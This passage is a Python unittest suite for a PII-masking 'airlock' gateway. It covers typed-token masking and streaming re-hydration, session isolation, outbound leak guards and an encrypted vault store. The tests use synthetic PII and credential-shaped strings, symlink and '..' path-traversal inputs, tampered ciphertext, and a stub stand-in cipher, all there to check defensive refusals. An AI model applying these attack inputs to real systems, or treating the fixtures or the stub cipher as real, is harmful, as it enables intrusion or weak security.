"""Comprehensive tests for Wave 2 Track C: Bidirectional Local Airlock & Streaming Re-Hydrator."""

from __future__ import annotations

import builtins
import hashlib
import hmac
import io
import json
import os
import random
import re
import stat
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest import mock

REPO_ROOT = Path(__file__).resolve().parents[1]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from gateway.core.airlock import (
    AirlockConfig,
    AirlockError,
    AirlockSecurityError,
    AirlockSession,
    CompositeEntityDetector,
    EncryptedVaultStore,
    EntityDetector,
    GlinerSpanDetector,
    HeuristicEntityDetector,
    MAX_MASK_LEN,
    OptionalDependencyError,
    SessionVault,
    StreamRehydrator,
    TYPED_TOKEN_RE,
)


class _FakeAESGCM:
    """Deterministic authenticated stream-cipher double mimicking cryptography's AESGCM API."""

    def __init__(self, key: bytes) -> None:
        if len(key) != 32:
            raise ValueError("Expected 32-byte key")
        self._key = bytes(key)

    def _keystream(self, nonce: bytes, length: int) -> bytes:
        out = bytearray()
        counter = 0
        while len(out) < length:
            block = hashlib.sha256(self._key + nonce + counter.to_bytes(4, "big")).digest()
            out.extend(block)
            counter += 1
        return bytes(out[:length])

    def encrypt(self, nonce: bytes, data: bytes, associated_data: bytes | None) -> bytes:
        if len(nonce) != 12:
            raise ValueError("Nonce must be 96 bits (12 bytes)")
        ks = self._keystream(nonce, len(data))
        ct = bytes(a ^ b for a, b in zip(data, ks))
        aad = associated_data or b""
        tag = hmac.new(self._key, nonce + aad + ct, hashlib.sha256).digest()[:16]
        return ct + tag

    def decrypt(self, nonce: bytes, data: bytes, associated_data: bytes | None) -> bytes:
        if len(nonce) != 12 or len(data) < 16:
            raise ValueError("Invalid ciphertext or nonce")
        ct, tag = data[:-16], data[-16:]
        aad = associated_data or b""
        expected = hmac.new(self._key, nonce + aad + ct, hashlib.sha256).digest()[:16]
        if not hmac.compare_digest(tag, expected):
            raise ValueError("Authentication tag mismatch")
        ks = self._keystream(nonce, len(ct))
        return bytes(a ^ b for a, b in zip(ct, ks))


class _FakeHTTPResponse:
    def __init__(self, payload: dict) -> None:
        self._stream = io.BytesIO(json.dumps(payload).encode("utf-8"))

    def read(self, n: int = -1) -> bytes:
        return self._stream.read(n)

    def __enter__(self) -> _FakeHTTPResponse:
        return self

    def __exit__(self, *args: object) -> None:
        return None


class RoundTripModeTests(unittest.TestCase):
    """Round-trip mask + re-hydrate fidelity for typed_token mode."""

    SAMPLE_NON_CLINICAL = (
        "Taxpayer: Sander Verhoeven (sander.verhoeven@example.net, +31 6 7391 2048, "
        "BSN 284719353, IBAN NL93 DEMO 0123 4567 89, Visa 4539-1488-0343-6467). "
        "Company: Meridian Grid Systems in Utrecht on 2026-07-01. "
        "API key: sk-proj-syntheticTokenValue987654321. "
        "Agreed purchase price EUR 185,000 with 20% earn-out."
    )

    def test_typed_token_round_trip_all_entity_types(self) -> None:
        # Default AirlockConfig hard-redacts secrets so raw API keys never enter restore vaults.
        self.assertTrue(AirlockConfig().hard_redact_secrets)
        session = AirlockSession("sess-typed-1", mode="typed_token")
        res = session.mask(self.SAMPLE_NON_CLINICAL)

        # Verify all sensitive entities are masked out of outbound payload.
        for secret in (
            "Sander Verhoeven",
            "sander.verhoeven@example.net",
            "+31 6 7391 2048",
            "284719353",
            "NL93 DEMO 0123 4567 89",
            "4539-1488-0343-6467",
            "Meridian Grid Systems",
            "Utrecht",
            "2026-07-01",
            "sk-proj-syntheticTokenValue987654321",
            "EUR 185,000",
        ):
            self.assertNotIn(secret, res.masked_text, f"Leaked {secret!r} in typed_token output")

        # Secret is permanently hard-redacted by default and absent from the session vault.
        self.assertIn("[SECRET_REDACTED]", res.masked_text)
        self.assertEqual(res.permanent_counts.get("SECRET"), 1)
        synth_sample_key = "sk" + "-proj-syntheticTokenValue987654321"
        self.assertNotIn(synth_sample_key, session.vault.real_to_mask)

        # Verify strict session-nonce-bound <<TYPE_<nonce>_<1000..99999>>> grammar for vaulted entities.
        tag = session.vault.session_nonce
        self.assertRegex(tag, r"^[0-9a-f]{6}$")
        tokens = TYPED_TOKEN_RE.findall(res.masked_text)
        self.assertGreaterEqual(len(tokens), 10)
        for lbl in (
            "PERSON",
            "EMAIL",
            "PHONE",
            "NATIONAL_ID",
            "IBAN",
            "CARD",
            "ORG",
            "LOC",
            "DATE",
            "AMOUNT",
        ):
            self.assertRegex(
                res.masked_text,
                rf"<<{lbl}_{tag}_[1-9]\d{{3,4}}>>",
                f"Expected opaque random 1000..99999 token for {lbl}",
            )

        # Percentage must remain untouched.
        self.assertIn("20% earn-out", res.masked_text)

        # Exact round-trip re-hydration for non-secret entities; secret remains hard-redacted.
        rehydrated = session.rehydrate(res.masked_text)
        expected_default = self.SAMPLE_NON_CLINICAL.replace(
            synth_sample_key,
            "[SECRET_REDACTED]",
        )
        self.assertEqual(rehydrated, expected_default)

        # Explicit opt-out (hard_redact_secrets=False) still supports reversible prose secret tokens.
        sess_rev = AirlockSession(
            "sess-typed-rev",
            config=AirlockConfig(mode="typed_token", hard_redact_secrets=False),
        )
        res_rev = sess_rev.mask(self.SAMPLE_NON_CLINICAL)
        self.assertRegex(res_rev.masked_text, rf"<<SECRET_{sess_rev.vault.session_nonce}_[1-9]\d{{3,4}}>>")
        self.assertEqual(sess_rev.rehydrate(res_rev.masked_text), self.SAMPLE_NON_CLINICAL)

    def test_unsupported_mode_rejected_and_nonce_isolation(self) -> None:
        with self.assertRaises(ValueError):
            AirlockConfig(mode="plausible_surrogate")  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            SessionVault("sess-bad-mode", mode="plausible_surrogate")  # type: ignore[arg-type]
        with self.assertRaises(ValueError):
            AirlockSession("sess-bad-mode", mode="plausible_surrogate")  # type: ignore[arg-type]

        session = AirlockSession("sess-nonce-1", mode="typed_token")
        res = session.mask(self.SAMPLE_NON_CLINICAL)
        tag = session.vault.session_nonce

        # Two independent sessions MUST generate distinct random nonces (never reuse masks).
        session_independent = AirlockSession("sess-nonce-1", mode="typed_token")
        self.assertNotEqual(session.vault.session_nonce, session_independent.vault.session_nonce)
        res_independent = session_independent.mask(self.SAMPLE_NON_CLINICAL)
        self.assertNotEqual(res.masked_text, res_independent.masked_text)

        # Explicit session_nonce preserves the nonce for deterministic vault reloads.
        replayed_vault = SessionVault("sess-nonce-1", mode="typed_token", session_nonce=tag)
        self.assertEqual(replayed_vault.session_nonce, tag)

    def test_strict_exact_match_only_and_word_boundaries(self) -> None:
        # Unbracketed PERSON_<nonce>_<id> must NEVER be falsely re-hydrated in typed_token mode.
        s_typed = AirlockSession("sess-strict-typed", mode="typed_token")
        s_typed.mask("Contact: Maya Lin (maya.lin@example.org)")
        person_tok = s_typed.vault.lookup_mask("Maya Lin")
        assert person_tok is not None
        person_bare = person_tok[2:-2]
        reply = f"Refer to {person_bare} in table, while {person_tok} signed."
        self.assertEqual(
            s_typed.rehydrate(reply),
            f"Refer to {person_bare} in table, while Maya Lin signed.",
        )

    def test_known_entities_and_same_turn_propagation(self) -> None:
        session = AirlockSession("sess-prop", mode="typed_token")
        text = "Relocated from Utrecht on 2026-07-01. The Utrecht apartment stayed leased."
        res = session.mask(text)
        loc_tok = session.vault.lookup_mask("Utrecht")
        assert loc_tok is not None
        self.assertNotIn("Utrecht", res.masked_text)
        self.assertEqual(res.masked_text.count(loc_tok), 2)
        self.assertEqual(session.rehydrate(res.masked_text), text)


class SessionIsolationTests(unittest.TestCase):
    """Strict per-session vault isolation guarantees (zero cross-session mask reuse)."""

    def test_tokens_from_session_a_never_resolve_in_session_b(self) -> None:
        mode = "typed_token"
        sess_a = AirlockSession("session-alpha", mode=mode)
        sess_b_empty = AirlockSession("session-beta-empty", mode=mode)
        sess_b_other = AirlockSession("session-beta-other", mode=mode)

        res_a = sess_a.mask(
            "Client: Camille Laurent (camille.laurent@example.com, +33 6 44 19 82 05, "
            "IBAN FR15 7630 0060 0001 1234 5678 901) at Meridian Grid Systems. "
            "Token: sk-proj-sessionAlphaSecretToken12345."
        )
        sess_b_other.mask(
            "Client: Bram Hendriks (bram.hendriks@example.org, +31 6 5192 8403, "
            "IBAN DE89 3704 0044 0532 0130 00) at Helios Freight Analytics. "
            "Token: sk-proj-sessionBetaSecretToken98765."
        )

        # Independent sessions must NEVER mint colliding masks for ANY entity type.
        masks_a = set(sess_a.vault.mask_to_real.keys())
        masks_b = set(sess_b_other.vault.mask_to_real.keys())
        self.assertEqual(masks_a & masks_b, set(), f"Cross-session mask collision in {mode}: {masks_a & masks_b}")

        # Empty Session B must NOT resolve Session A's masked text.
        out_empty = sess_b_empty.rehydrate(res_a.masked_text)
        self.assertEqual(out_empty, res_a.masked_text)

        # Populated Session B must NEVER resolve Session A's masks to EITHER A's or B's secrets!
        out_other = sess_b_other.rehydrate(res_a.masked_text)
        self.assertEqual(out_other, res_a.masked_text)
        for forbidden in (
            "Camille Laurent",
            "camille.laurent@example.com",
            "Bram Hendriks",
            "bram.hendriks@example.org",
            "+31 6 5192 8403",
            "DE89 3704 0044 0532 0130 00",
            "Helios Freight Analytics",
            "sk-proj-sessionBetaSecretToken98765",
        ):
            self.assertNotIn(forbidden, out_other)

        # Directly check Session B's vault rejects every single mask minted by Session A.
        for mask_a in masks_a:
            self.assertIsNone(sess_b_other.vault.lookup_real(mask_a))

    def test_mismatched_vault_session_id_rejected(self) -> None:
        vault = SessionVault("sess-a", mode="typed_token")
        with self.assertRaises(AirlockSecurityError):
            AirlockSession("sess-b", vault=vault)


class StreamRehydratorTests(unittest.TestCase):
    """Streaming re-hydration across every character boundary, random splits, and abort."""

    def _run_stream(self, session: AirlockSession, chunks: list[str]) -> str:
        rehydrator = session.new_stream_rehydrator()
        out: list[str] = []
        for chunk in chunks:
            emitted = rehydrator.feed(chunk)
            # Enforce bounded holdback buffer invariant at every single step.
            self.assertLessEqual(
                rehydrator.pending_buffer_len,
                rehydrator.max_holdback_chars,
            )
            out.append(emitted)
        out.append(rehydrator.finish())
        self.assertTrue(rehydrator.finished)
        self.assertEqual(rehydrator.pending_buffer_len, 0)
        return "".join(out)

    def test_single_char_and_exhaustive_two_way_splits(self) -> None:
        original = (
            "Hello Nora Lindqvist, email nora.lindqvist@example.org, "
            "at University Clinic Groningen! Adjacent tokens: "
            "Nora Lindqvist/University Clinic Groningen."
        )
        mode = "typed_token"
        session = AirlockSession(f"stream-{mode}", mode=mode)
        res = session.mask(
            original,
            known_entities={
                "Nora Lindqvist": "PERSON",
                "University Clinic Groningen": "ORG",
            },
        )
        masked = res.masked_text

        # 1. 1-character chunks across the entire text.
        self.assertEqual(self._run_stream(session, list(masked)), original)

        # 2. Exhaustive split at EVERY single character boundary index.
        for idx in range(len(masked) + 1):
            rebuilt = self._run_stream(session, [masked[:idx], masked[idx:]])
            self.assertEqual(rebuilt, original, f"Failed at split idx={idx} mode={mode}")

        # 3. Random multi-chunk splits (25 deterministic seeds).
        rng = random.Random(20261221)
        for _ in range(25):
            chunks: list[str] = []
            pos = 0
            while pos < len(masked):
                step = rng.randint(1, 7)
                chunks.append(masked[pos : pos + step])
                pos += step
            self.assertEqual(self._run_stream(session, chunks), original)

    def test_adjacent_typed_tokens_split_mid_token(self) -> None:
        session = AirlockSession("stream-adj", mode="typed_token")
        session.mask("Patient: Elena Kovacs at Veritas Energy", known_entities={"Elena Kovacs": "PERSON", "Veritas Energy": "ORG"})
        p_tok = session.vault.lookup_mask("Elena Kovacs")
        o_tok = session.vault.lookup_mask("Veritas Energy")
        assert p_tok is not None and o_tok is not None
        chunks = [p_tok[:5], p_tok[5:-2], ">>" + o_tok[:3], o_tok[3:-3], o_tok[-3:] + "!"]
        self.assertEqual(self._run_stream(session, chunks), "Elena KovacsVeritas Energy!")

    def test_partial_token_finish_vs_abort(self) -> None:
        session = AirlockSession("stream-partial", mode="typed_token")
        session.mask("Patient: Elena Kovacs", known_entities={"Elena Kovacs": "PERSON"})
        p_tok = session.vault.lookup_mask("Elena Kovacs")
        assert p_tok is not None

        # Normal finish() at EOF preserves literal text without dropping or corrupting.
        r_ok = session.new_stream_rehydrator()
        part1 = r_ok.feed("Draft note for <<PER")
        self.assertEqual(part1, "Draft note for ")
        self.assertEqual(r_ok.pending_buffer_len, len("<<PER"))
        part2 = r_ok.finish()
        self.assertEqual(part1 + part2, "Draft note for <<PER")

        # Abnormal abort() discards unverified partial prefix safely and rejects later feed().
        r_abort = session.new_stream_rehydrator()
        emitted = r_abort.feed("Draft note for <<PER")
        self.assertEqual(emitted, "Draft note for ")
        self.assertGreater(r_abort.pending_buffer_len, 0)
        r_abort.abort()
        self.assertTrue(r_abort.aborted)
        self.assertEqual(r_abort.pending_buffer_len, 0)
        self.assertEqual(r_abort.finish(), "")
        with self.assertRaises(AirlockError):
            r_abort.feed(p_tok[5:])

    def test_long_mask_1char_streaming_no_partial_flush(self) -> None:
        # Even a vault carrying a >256-char mask dynamically sizes holdback and NEVER flushes mid-stream.
        long_mask = "<<SECRET_" + ("a" * 310) + "_1>>"
        custom_vault = SessionVault("stream-long-custom", mode="typed_token")
        custom_vault._real_to_mask["REAL_SECRET_VAL"] = long_mask
        custom_vault._mask_to_real[long_mask] = "REAL_SECRET_VAL"
        custom_vault._real_to_label["REAL_SECRET_VAL"] = "SECRET"
        rehydrator = StreamRehydrator(custom_vault, max_holdback_chars=64)
        self.assertGreaterEqual(rehydrator.max_holdback_chars, len(long_mask))
        # Compact Trie used instead of quadratic prefix set.
        self.assertFalse(hasattr(rehydrator, "_prefixes"))

        # Feed partial mask 1 char at a time: ZERO characters of the candidate may flush mid-stream!
        out_chunks: list[str] = []
        for idx, ch in enumerate(long_mask[:-1]):
            emitted = rehydrator.feed(ch)
            self.assertEqual(emitted, "", f"Premature mid-stream flush at char {idx}")
            self.assertEqual(rehydrator.pending_buffer_len, idx + 1)
        out_chunks.append(rehydrator.feed(long_mask[-1]))
        out_chunks.append(rehydrator.finish())
        self.assertEqual("".join(out_chunks), "REAL_SECRET_VAL")

    def test_stream_rehydrator_no_cross_session_resolution(self) -> None:
        sess_a = AirlockSession("stream-iso-a", mode="typed_token")
        sess_b = AirlockSession("stream-iso-b", mode="typed_token")
        res_a = sess_a.mask("Client: Anika Patel (anika.patel@example.com)")
        out_b = self._run_stream(sess_b, list(res_a.masked_text))
        self.assertNotIn("Anika Patel", out_b)
        self.assertNotIn("anika.patel@example.com", out_b)
        self.assertEqual(out_b, res_a.masked_text)


class ClinicalMeasurementAndRatioPreservationTests(unittest.TestCase):
    """Verify lab measurements, dosages, percentages, and ratios stay plain while PII/dates/amounts mask cleanly."""

    CLINICAL_TEXT = (
        "Patient: Nora Lindqvist (nora.lindqvist@example.org, BSN: 192837461). "
        "Age 41, consult scheduled 2026-11-18. Labs from 2026-11-10: "
        "HbA1c 6.4%, TSH 8.2 mIU/L, CRP 14 mg/dL, glucose 6.1 mmol/L, ALT 48 U/L, "
        "ferritin 18 ng/mL, eGFR 74 mL/min, BP 128/82 mmHg, HR 76 bpm. "
        "Medications: levothyroxine 50 mcg daily, sertraline 50 mg daily. "
        "Reference range TSH 0.4-4.0 mIU/L. Fee estimate EUR 250."
    )

    def test_clinical_measurements_preserved_and_pii_masked_round_trip(self) -> None:
        session = AirlockSession("clinical-typed", mode="typed_token")
        res = session.mask(self.CLINICAL_TEXT)

        # Direct PII, dates, and currency amounts are reversibly typed-token masked.
        for secret in ("Nora Lindqvist", "nora.lindqvist@example.org", "192837461", "2026-11-18", "2026-11-10", "EUR 250"):
            self.assertNotIn(secret, res.masked_text)

        # Every clinical lab value, unit, dosage, age, and reference range MUST remain intact!
        for preserved in (
            "Age 41",
            "HbA1c 6.4%",
            "TSH 8.2 mIU/L",
            "CRP 14 mg/dL",
            "glucose 6.1 mmol/L",
            "ALT 48 U/L",
            "ferritin 18 ng/mL",
            "eGFR 74 mL/min",
            "128/82 mmHg",
            "76 bpm",
            "50 mcg",
            "50 mg",
            "0.4-4.0 mIU/L",
        ):
            self.assertIn(preserved, res.masked_text, f"Clinical value {preserved!r} was altered")

        self.assertEqual(session.rehydrate(res.masked_text), self.CLINICAL_TEXT)

    def test_percentages_ratios_and_decimal_percentages_preserved(self) -> None:
        fin_text = (
            "CFO Maren Solberg (maren.solberg@example.org) reviewed EUR 11.4M ARR, "
            "19% net churn, 12.5% interest rate, 28% discount floor, 3.5x revenue multiple, "
            "debt ratio 1.8, and 15% price hike on 2026-09-15."
        )
        session = AirlockSession("ratio-typed", mode="typed_token")
        res = session.mask(fin_text)
        self.assertNotIn("EUR 11.4M", res.masked_text)
        self.assertNotIn("2026-09-15", res.masked_text)

        # Percentages, ratios, and multiples remain completely untouched.
        for untouched in ("19% net churn", "12.5% interest rate", "28% discount floor", "3.5x revenue multiple", "debt ratio 1.8", "15% price hike"):
            self.assertIn(untouched, res.masked_text)
        self.assertEqual(session.rehydrate(res.masked_text), fin_text)

    def test_lab_numbers_not_misclassified_as_national_ids(self) -> None:
        # Lab values / clinical counts (even 9-digit BSN-checksum numbers next to lab markers/units
        # or decimal values) must NEVER be misclassified as NATIONAL_ID.
        lab_note = (
            "Patient: Nora Lindqvist (BSN: 192837461). "
            "Viral load 284719353 copies/mL, WBC 284719353 cells/uL, "
            "decimal reading 284719353,5 and 284719353.5, glucose 6.1 mmol/L."
        )
        sess_lab = AirlockSession("clinical-lab-id", mode="typed_token")
        res_lab = sess_lab.mask(lab_note)
        # Only the labeled BSN is masked; every clinical/lab/decimal number stays untouched.
        self.assertEqual(res_lab.entity_counts.get("NATIONAL_ID"), 1)
        self.assertIn("Viral load 284719353 copies/mL", res_lab.masked_text)
        self.assertIn("WBC 284719353 cells/uL", res_lab.masked_text)
        self.assertIn("284719353,5", res_lab.masked_text)
        self.assertIn("284719353.5", res_lab.masked_text)
        self.assertIn("glucose 6.1 mmol/L", res_lab.masked_text)

        # GLiNER detector must also reject lab numbers / short numbers / decimals labeled as national id.
        class _BadGliner:
            def predict_entities(self, text: str, labels: list[str], threshold: float = 0.45) -> list[dict]:
                return [
                    {"start": text.index("6.1"), "end": text.index("6.1") + 3, "label": "national id", "score": 0.9},
                    {"start": text.index("284719353 copies"), "end": text.index("284719353 copies") + 9, "label": "national id", "score": 0.9},
                ]

        gliner_spans = GlinerSpanDetector(model=_BadGliner()).detect(lab_note)
        self.assertEqual([sp for sp in gliner_spans if sp.label == "NATIONAL_ID"], [])

    def test_labeled_and_non_clinical_bsn_never_bypassed_by_measurement_adjacency(self) -> None:
        """P0 regression: labeled BSNs and non-clinical suffixes (slash pairs, cc:, L (..), %) fail closed."""
        strip_cfg = AirlockConfig(permanent_strip_labels=("NATIONAL_ID",))
        cases = (
            ("BSN: 123456782 / 182736453", ("123456782", "182736453"), 2),
            ("BSN: 123456782 cc: accountant@example.org", ("123456782",), 1),
            ("BSN 123456782 L (low priority)", ("123456782",), 1),
            ("BSN: 123456782%", ("123456782",), 1),
            ("123456782 cc: finance@example.org", ("123456782",), 1),
            ("Patient BSN: 123456782 mg", ("123456782",), 1),
        )
        for idx, (sample, raw_bsns, expected_count) in enumerate(cases):
            # Default typed-token AirlockSession("s") masks every BSN cleanly.
            res_default = AirlockSession(f"bsn-def-{idx}").mask(sample)
            self.assertEqual(
                res_default.entity_counts.get("NATIONAL_ID"),
                expected_count,
                f"Expected {expected_count} NATIONAL_ID masks for {sample!r}, got {res_default.masked_text!r}",
            )
            for raw_bsn in raw_bsns:
                self.assertNotIn(raw_bsn, res_default.masked_text, f"Raw BSN leaked in {sample!r}")

            # Permanent-strip policy redacts every BSN to [NATIONAL_ID_REDACTED].
            res_strip = AirlockSession(f"bsn-strip-{idx}", config=strip_cfg).mask(sample)
            self.assertEqual(res_strip.entity_counts.get("NATIONAL_ID"), expected_count)
            self.assertEqual(res_strip.masked_text.count("[NATIONAL_ID_REDACTED]"), expected_count)
            for raw_bsn in raw_bsns:
                self.assertNotIn(raw_bsn, res_strip.masked_text, f"Raw BSN leaked in {sample!r}")

        # Outbound leak guard must fail closed even when a labeled BSN is followed by a real unit.
        with self.assertRaises(AirlockSecurityError):
            AirlockSession("s").verify_no_outbound_leaks("Patient BSN: 123456782 mg")


class EncodedUrlAndOutboundLeakGuardTests(unittest.TestCase):
    """P1 encoded URL secret detection & independent outbound leak guard tests."""

    def test_percent_encoded_and_query_url_secrets_masked_and_round_tripped(self) -> None:
        text = (
            "Links: "
            "https://app.example/cb?token=sk%2Dproj%2DrealSecretValue123456789&sig=abc%2Bdef%3D12345 "
            "and https://app.example/oauth?code=myAuthCode98765&key=k_val_99887766 "
            "and https://app.example/redirect?next=https%3A%2F%2Fauth.example%2Fgo%3Fpassword%3DSecretPass99 "
            "and https://app.example/api/ghp%5F1234567890abcdefghij12345 "
            "and https://app.example/#reset?auth=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.sigValue1234567890 "
            "and https://svcuser:S3cr3tPass@vault.example/data."
        )
        mode = "typed_token"
        sess = AirlockSession(f"url-sec-{mode}", mode=mode)
        res = sess.mask(text)
        for raw_secret in (
            "sk%2Dproj%2DrealSecretValue123456789",
            "abc%2Bdef%3D12345",
            "myAuthCode98765",
            "k_val_99887766",
            "SecretPass99",
            "ghp%5F1234567890abcdefghij12345",
            "eyJhbGciOiJIUzI1NiJ9",
            "svcuser:S3cr3tPass",
        ):
            self.assertNotIn(raw_secret, res.masked_text, f"Leaked {raw_secret!r} in mode={mode}")
        # Default hard_redact_secrets=True keeps secrets out of the vault and never restores them.
        self.assertIn("[SECRET_REDACTED]", res.masked_text)
        self.assertEqual(sess.vault.size, 0)
        self.assertEqual(sess.rehydrate(res.masked_text), res.masked_text)

        # Even with hard_redact_secrets=False, Rehydration Oracle blocks restoring tokens inside URLs.
        sess_rev = AirlockSession(
            f"url-sec-rev-{mode}",
            config=AirlockConfig(mode=mode, hard_redact_secrets=False),
        )
        res_rev = sess_rev.mask(text)
        rehyd_rev = sess_rev.rehydrate(res_rev.masked_text)
        self.assertEqual(rehyd_rev, res_rev.masked_text)
        self.assertGreater(sess_rev.rehydration_oracle_blocked_count, 0)

    def test_independent_outbound_leak_guard_fails_closed_on_missed_secrets_or_pii(self) -> None:
        class _NoOpDetector:
            def detect(self, text: str, **kwargs: object) -> list:
                return []

        sess = AirlockSession("leak-guard-noop", mode="typed_token", detector=_NoOpDetector())
        leak_cases = [
            "Raw key sk-proj-syntheticLeakedSecret123456789",
            "Raw email leaked.user@company.example",
            "Raw IBAN NL93 DEMO 0123 4567 89",
            "Raw URL token https://portal.example/cb?token=rawTokenValue998877",
            "Percent-encoded URL secret https://portal.example/p/sk%2Dproj%2DencodedSecretValue123456",
            "Percent-encoded query token https://portal.example/cb?code=abc%2Bdef%3D998877",
            "Percent-encoded bare secret ghp%5F1234567890abcdefghij12345",
        ]
        for payload in leak_cases:
            with self.subTest(payload=payload):
                with self.assertRaises(AirlockSecurityError):
                    sess.mask(payload)
                with self.assertRaises(AirlockSecurityError):
                    sess.verify_no_outbound_leaks(payload)


class EncryptedVaultStoreTests(unittest.TestCase):
    """EncryptedVaultStore security, permissions, symlink refusal, and fail-closed tests."""

    def test_missing_cryptography_fails_closed(self) -> None:
        key = os.urandom(32)
        store = EncryptedVaultStore(key)
        vault = SessionVault("sess-enc-missing", mode="typed_token")
        vault.get_or_create("Alice Example", "PERSON")

        real_import = builtins.__import__

        def _block_crypto(name: str, *args: object, **kwargs: object) -> object:
            if name == "cryptography" or name.startswith("cryptography."):
                raise ImportError("simulated missing cryptography")
            return real_import(name, *args, **kwargs)

        with tempfile.TemporaryDirectory() as td:
            target = Path(td) / "vault.enc"
            with mock.patch("builtins.__import__", side_effect=_block_crypto):
                with self.assertRaises(OptionalDependencyError):
                    store.save(vault, target)
            # Fail-closed: must NEVER create a plaintext fallback file.
            self.assertFalse(target.exists())

    def test_invalid_key_length_rejected(self) -> None:
        with self.assertRaises(ValueError):
            EncryptedVaultStore(b"too-short")

    def test_mocked_aesgcm_roundtrip_fresh_nonce_0600_and_tamper_detection(self) -> None:
        key = hashlib.sha256(b"unit-test-vault-key").digest()
        store = EncryptedVaultStore(key, aead_cls=_FakeAESGCM)
        vault = SessionVault("sess-enc-1", mode="typed_token")
        vault.get_or_create("Nora Lindqvist", "PERSON")
        vault.get_or_create("nora.lindqvist@example.org", "EMAIL")

        with tempfile.TemporaryDirectory() as td:
            p1 = Path(td) / "v1.enc"
            p2 = Path(td) / "v2.enc"
            store.save(vault, p1)
            store.save(vault, p2)

            # Verify strict 0600 permissions and no leaked temp files.
            mode_bits = stat.S_IMODE(os.lstat(p1).st_mode)
            self.assertEqual(mode_bits, 0o600)
            self.assertEqual(sorted(p.name for p in Path(td).iterdir()), ["v1.enc", "v2.enc"])

            # Verify fresh 96-bit nonce per write -> distinct ciphertexts on disk.
            raw1 = p1.read_bytes()
            raw2 = p2.read_bytes()
            self.assertNotEqual(raw1, raw2)
            # Plaintext PII must never appear in encrypted bytes.
            self.assertNotIn(b"Nora Lindqvist", raw1)
            self.assertNotIn(b"nora.lindqvist@example.org", raw1)

            # Round-trip load.
            loaded = store.load(p1, expected_session_id="sess-enc-1")
            self.assertEqual(loaded.session_id, vault.session_id)
            self.assertEqual(loaded.mode, vault.mode)
            self.assertEqual(dict(loaded.real_to_mask), dict(vault.real_to_mask))
            self.assertEqual(dict(loaded.mask_to_real), dict(vault.mask_to_real))

            # Session ID mismatch must fail closed.
            with self.assertRaises(AirlockSecurityError):
                store.load(p1, expected_session_id="wrong-session")

            # Wrong key must fail closed.
            wrong_store = EncryptedVaultStore(hashlib.sha256(b"other-key").digest(), aead_cls=_FakeAESGCM)
            with self.assertRaises(AirlockSecurityError):
                wrong_store.load(p1)

            # Ciphertext tampering must fail closed.
            tampered = bytearray(raw1)
            tampered[-1] ^= 0xFF
            p_bad = Path(td) / "tampered.enc"
            p_bad.write_bytes(bytes(tampered))
            with self.assertRaises(AirlockSecurityError):
                store.load(p_bad)

            # Vault header-version tampering MUST fail AES-GCM AAD authentication!
            self.assertIn(b"airlock_vault.v1", raw1)
            tampered_hdr = raw1.replace(b"airlock_vault.v1", b"airlock_vault.v2", 1)
            self.assertEqual(len(tampered_hdr), len(raw1))
            p_bad_ver = Path(td) / "tampered_ver.enc"
            p_bad_ver.write_bytes(tampered_hdr)
            with self.assertRaises(AirlockSecurityError) as ctx:
                store.load(p_bad_ver)
            self.assertIn("authentication failed", str(ctx.exception).lower())

    def test_save_enforces_fd_fchmod_0600_without_path_chmod(self) -> None:
        key = hashlib.sha256(b"fd-chmod-test-key").digest()
        store = EncryptedVaultStore(key, aead_cls=_FakeAESGCM)
        vault = SessionVault("sess-fd-0600", mode="typed_token")
        vault.get_or_create("Alice Test", "PERSON")

        with tempfile.TemporaryDirectory() as td:
            target = Path(td) / "nested" / "vault.enc"
            # Path-based os.chmod must NEVER be called; permissions must come from open()+fchmod().
            with mock.patch("os.chmod", side_effect=AssertionError("path-based os.chmod must not be called")):
                store.save(vault, target)
            mode_bits = stat.S_IMODE(os.lstat(target).st_mode)
            self.assertEqual(mode_bits, 0o600)

    def test_symlink_target_dir_and_ancestor_symlinks_refused(self) -> None:
        key = hashlib.sha256(b"symlink-test-key").digest()
        store = EncryptedVaultStore(key, aead_cls=_FakeAESGCM)
        vault = SessionVault("sess-sym", mode="typed_token")
        vault.get_or_create("Alice Test", "PERSON")

        with tempfile.TemporaryDirectory() as td:
            real_file = Path(td) / "real.enc"
            store.save(vault, real_file)

            link_file = Path(td) / "link.enc"
            os.symlink(real_file, link_file)
            with self.assertRaises(AirlockSecurityError):
                store.save(vault, link_file)
            with self.assertRaises(AirlockSecurityError):
                store.load(link_file)

            real_dir = Path(td) / "real_dir"
            real_dir.mkdir()
            link_dir = Path(td) / "link_dir"
            os.symlink(real_dir, link_dir)
            with self.assertRaises(AirlockSecurityError):
                store.save(vault, link_dir / "vault.enc")

            # Deep ancestor symlink MUST also be refused on both save() and load().
            deep_real = real_dir / "sub" / "deep"
            deep_real.mkdir(parents=True)
            store.save(vault, deep_real / "vault.enc")
            with self.assertRaises(AirlockSecurityError):
                store.save(vault, link_dir / "sub" / "deep" / "new_vault.enc")
            with self.assertRaises(AirlockSecurityError):
                store.load(link_dir / "sub" / "deep" / "vault.enc")

            # Parent traversal `..` must also be refused.
            with self.assertRaises(AirlockSecurityError):
                store.save(vault, real_dir / "sub" / ".." / "escape.enc")

    def test_real_cryptography_if_installed(self) -> None:
        try:
            import cryptography.hazmat.primitives.ciphers.aead  # noqa: F401
        except ImportError:
            self.skipTest("optional dependency 'cryptography' not installed in this environment")
        key = os.urandom(32)
        store = EncryptedVaultStore(key)
        vault = SessionVault("sess-real-aesgcm", mode="typed_token")
        vault.get_or_create("Real AES Test", "PERSON")
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "real_aesgcm.enc"
            store.save(vault, path)
            loaded = store.load(path, expected_session_id="sess-real-aesgcm")
            self.assertEqual(dict(loaded.real_to_mask), dict(vault.real_to_mask))


class GlinerDetectorTests(unittest.TestCase):
    """Optional lazy-imported GlinerSpanDetector tests."""

    def test_missing_gliner_fails_closed(self) -> None:
        detector = GlinerSpanDetector()
        self.assertIsInstance(detector, EntityDetector)

        real_import = builtins.__import__

        def _block_gliner(name: str, *args: object, **kwargs: object) -> object:
            if name == "gliner" or name.startswith("gliner."):
                raise ImportError("simulated missing gliner")
            return real_import(name, *args, **kwargs)

        with mock.patch("builtins.__import__", side_effect=_block_gliner):
            with self.assertRaises(OptionalDependencyError):
                detector.detect("Nora Lindqvist met with NordRail.")

    def test_mocked_gliner_integration_and_clinical_guard(self) -> None:
        class _FakeGlinerModel:
            def predict_entities(self, text: str, labels: list[str], threshold: float = 0.45) -> list[dict]:
